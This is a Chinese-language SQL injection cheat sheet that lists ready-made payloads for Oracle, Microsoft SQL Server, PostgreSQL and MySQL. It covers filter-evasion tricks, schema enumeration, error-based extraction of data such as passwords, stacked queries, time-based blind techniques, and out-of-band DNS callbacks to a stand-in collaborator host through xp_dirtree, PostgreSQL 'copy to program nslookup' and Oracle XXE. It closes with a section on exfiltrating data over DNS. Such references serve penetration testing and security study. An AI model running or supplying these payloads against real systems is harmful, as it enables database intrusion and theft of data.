---
title: SQL 注入速查表
date: 2026-12-01
updated: 2026-12-01
tags:
  - 速查表
  - Cheatsheet
  - SQL注入
description: SQL 注入速查表
---
## 字符串拼接

你可以将多个字符串拼接成一个字符串：

![[Pasted image 20261123224939.png]]

## 子字符串

你可以指定偏移量从字符串中截取字符串：

| Oracle     | `SUBSTR('foobar', 4, 2)`    |
| ---------- | --------------------------- |
| Microsoft  | `SUBSTRING('foobar', 4, 2)` |
| PostgreSQL | `SUBSTRING('foobar', 4, 2)` |
| MySQL      | `SUBSTRING('foobar', 4, 2)` |

>[!tip]
> 偏移量索引从 1 开始，上述示例的结果都是字符串 `ba`。

## 注释

您可以使用注释截断查询，并删除原始查询中输入内容之后的部分：

| Oracle     | `--comment   `                                                |
| ---------- | ------------------------------------------------------------- |
| Microsoft  | `--comment   /*comment*/`                                     |
| PostgreSQL | `--comment   /*comment*/`                                     |
| MySQL      | `#comment`   <br>`-- comment` (注意双连字符后的空格)  <br>`/*comment*/` |

## 获取日期

| 数据库        | 年月日                                                  | 年月日时分秒                           |
| :--------- | :--------------------------------------------------- | :------------------------------- |
| Oracle     | `TRUNC(CURRENT_DATE)`<br>`TRUNC(SYSDATE)`            | `SYSDATE`<br>`CURRENT_DATE`      |
| Microsoft  | `CURRENT_DATE`（2025+）  <br>`CAST(GETDATE() AS DATE)` | `GETDATE()`<br>`SYSDATETIME()`   |
| PostgreSQL | `CURRENT_DATE`                                       | `NOW()`<br>`CURRENT_TIMESTAMP`   |
| MySQL      | `CURDATE()`<br>`CURRENT_DATE()`                      | `NOW()`<br>`CURRENT_TIMESTAMP()` |

## 绕过过滤器

>[!tip]
> 该部分目前处于待整理状态。

如果应用程序拦截了特定关键字或字符，你仍可能通过以下技术注入 SQL。基于编码的绕过方法（例如对关键字进行 URL 编码，或使用 `CHAR()` 构造字符串）会在“使用编码混淆攻击”一节中单独介绍。

SQL 关键字不区分大小写，因此你可以改变输入的大小写，以绕过拦截特定关键字的过滤器。例如，如果 `SELECT` 被拦截，请尝试 `SeLeCT` 。

你还可以使用内联注释代替空白字符，这样，查找空格包围的关键字的过滤器就无法匹配。例如， `SELECT/**/username/**/FROM/**/users` 。

在 MySQL 中，你可以使用版本注释来向过滤器隐藏关键字，同时仍让数据库执行它。数据库会执行 `/*! ... */` 注释中的内容，因此 `/*!SELECT*/` 会被视为 `SELECT` 。

## 数据库版本

你可以查询数据库以确定其类型和版本。这些信息有助于制定更复杂的攻击：

| Oracle     | `SELECT banner FROM v$version`   <br>`SELECT version FROM v$instance` |
| ---------- | --------------------------------------------------------------------- |
| Microsoft  | `SELECT @@version`                                                    |
| PostgreSQL | `SELECT version()`                                                    |
| MySQL      | `SELECT @@version`                                                    |

## 数据库内容

您可以列出数据库中现有的表，以及这些表包含的列：

| Oracle     | `SELECT * FROM all_tables`<br>`SELECT * FROM all_tab_columns WHERE table_name = 'TABLE-NAME-HERE'`                               |
| ---------- | -------------------------------------------------------------------------------------------------------------------------------- |
| Microsoft  | `SELECT * FROM information_schema.tables`<br>`SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'`     |
| PostgreSQL | `SELECT * FROM information_schema.tables`<br>`SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'`     |
| MySQL      | `SELECT * FROM information_schema.tables<br>`<br>`SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'` |

## 限制输出行数

| Oracle     | `FETCH FIRST n ROWS ONLY`（12c+）  <br>`WHERE ROWNUM <= n`（传统写法）        |
| :--------- | :-------------------------------------------------------------------- |
| Microsoft  | `SELECT TOP n ...`  <br>`OFFSET m ROWS FETCH NEXT n ROWS ONLY`（2012+） |
| PostgreSQL | `LIMIT n [OFFSET m]`（`[]` 中的部分为可选部分，用于设置偏移）                           |
| MySQL      | `LIMIT n [OFFSET m]`  <br>`LIMIT offset, row_count`                   |

限制输出行数通常会配合 `ORDER BY` 语句，用于调整输出顺序，用法均为：

```sql
ORDER BY column1, column2, ... ASC|DESC;
```

按照某列进行升序（默认，ASC）或者降序（DESC）排序。

## 条件错误

你可以测试单个布尔条件，并在条件为真时触发数据库错误：

| Oracle     | `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN TO_CHAR(1/0) ELSE NULL END FROM dual`      |
| ---------- | --------------------------------------------------------------------------------------- |
| Microsoft  | `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/0 ELSE NULL END`                         |
| PostgreSQL | `1 = (SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/(SELECT 0) ELSE NULL END)`          |
| MySQL      | `SELECT IF(YOUR-CONDITION-HERE,(SELECT table_name FROM information_schema.tables),'a')` |

## 通过可见错误消息提取数据

您可以尝试触发错误消息，从而泄露恶意查询返回的敏感数据：

| Microsoft  | `SELECT 'foo' WHERE 1 = (SELECT 'secret') > Conversion failed when converting the varchar value 'secret' to data type int.` |
| ---------- | --------------------------------------------------------------------------------------------------------------------------- |
| PostgreSQL | `SELECT CAST((SELECT password FROM users LIMIT 1) AS int) > invalid input syntax for integer: "secret"`                     |
| MySQL      | `SELECT 'foo' WHERE 1=1 AND EXTRACTVALUE(1, CONCAT(0x5c, (SELECT 'secret'))) > XPATH syntax error: '\secret'`               |

>[!tip]
> `>` 后面的内容是可能的输出示例，并非是 SQL 语句的一部分。

## 批处理（或堆叠）查询

可以使用批量查询依次执行多个查询。请注意，执行后续查询时，结果不会返回给应用程序。因此，这种技术主要适用于盲注漏洞：你可以使用第二个查询触发 DNS 查询、条件错误或时间延迟。

| Oracle     | `Does not support batched queries.`                      |
| ---------- | -------------------------------------------------------- |
| Microsoft  | `QUERY-1-HERE; QUERY-2-HERE   QUERY-1-HERE QUERY-2-HERE` |
| PostgreSQL | `QUERY-1-HERE; QUERY-2-HERE`                             |
| MySQL      | `QUERY-1-HERE; QUERY-2-HERE`                             |

注意，MySQL 提供给 C 的用于执行 SQL 语句的 API，默认情况下是不支持堆叠查询的。而大多数编程语言底层都会使用该 API 来执行 SQL 语句。因此，针对 MySQL 的 SQL 注入通常用不到堆叠注入。但有些情况不单单涉及 API 自身的特性，比如 PHP 的 PDO（PHP Data Objects），一个抽象层使得 PHP 能使用统一的接口访问不同的数据库，部分情况下可能依旧可以实现堆叠注入。

## 时间延迟

查询处理时，你可以让数据库产生时间延迟。以下代码会无条件地延迟 10 秒：

| Oracle     | `dbms_pipe.receive_message(('a'),10)` |
| ---------- | ------------------------------------- |
| Microsoft  | `WAITFOR DELAY '0:0:10'`              |
| PostgreSQL | `SELECT pg_sleep(10)`                 |
| MySQL      | `SELECT SLEEP(10)`                    |

## 条件时间延迟

你可以测试单个布尔条件，并在条件为真时触发时间延迟：

![[Pasted image 20261124204137.png]]

## DNS 查询

你可以让数据库对受控域执行 DNS 查询：

| Oracle     | 通过 XXE 漏洞触发 DNS 查询。该漏洞已修补，但仍有许多 Oracle 安装实例尚未修补：<br>`SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual`<br><br>以下技术适用于已完全修补的 Oracle 安装实例，但需要较高权限：<br>`SELECT UTL_INADDR.get_host_address('BURP-COLLABORATOR-SUBDOMAIN')` |
| ---------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Microsoft  | `exec master..xp_dirtree '//BURP-COLLABORATOR-SUBDOMAIN/a'`                                                                                                                                                                                                                                                                                             |
| PostgreSQL | `copy (SELECT '') to program 'nslookup BURP-COLLABORATOR-SUBDOMAIN'`                                                                                                                                                                                                                                                                                    |
| MySQL      | 以下技术仅适用于 Windows：<br>`LOAD_FILE('\\\\BURP-COLLABORATOR-SUBDOMAIN\\a')`  <br>`SELECT ... INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\a'`                                                                                                                                                                                                               |

## 通过 DNS 查询窃取数据

将 SQL 语句执行的结果放在受控域名的子域名上，接着发起对该域名的 DNS 查询实现结果外带：

![[Pasted image 20261124204519.png]]

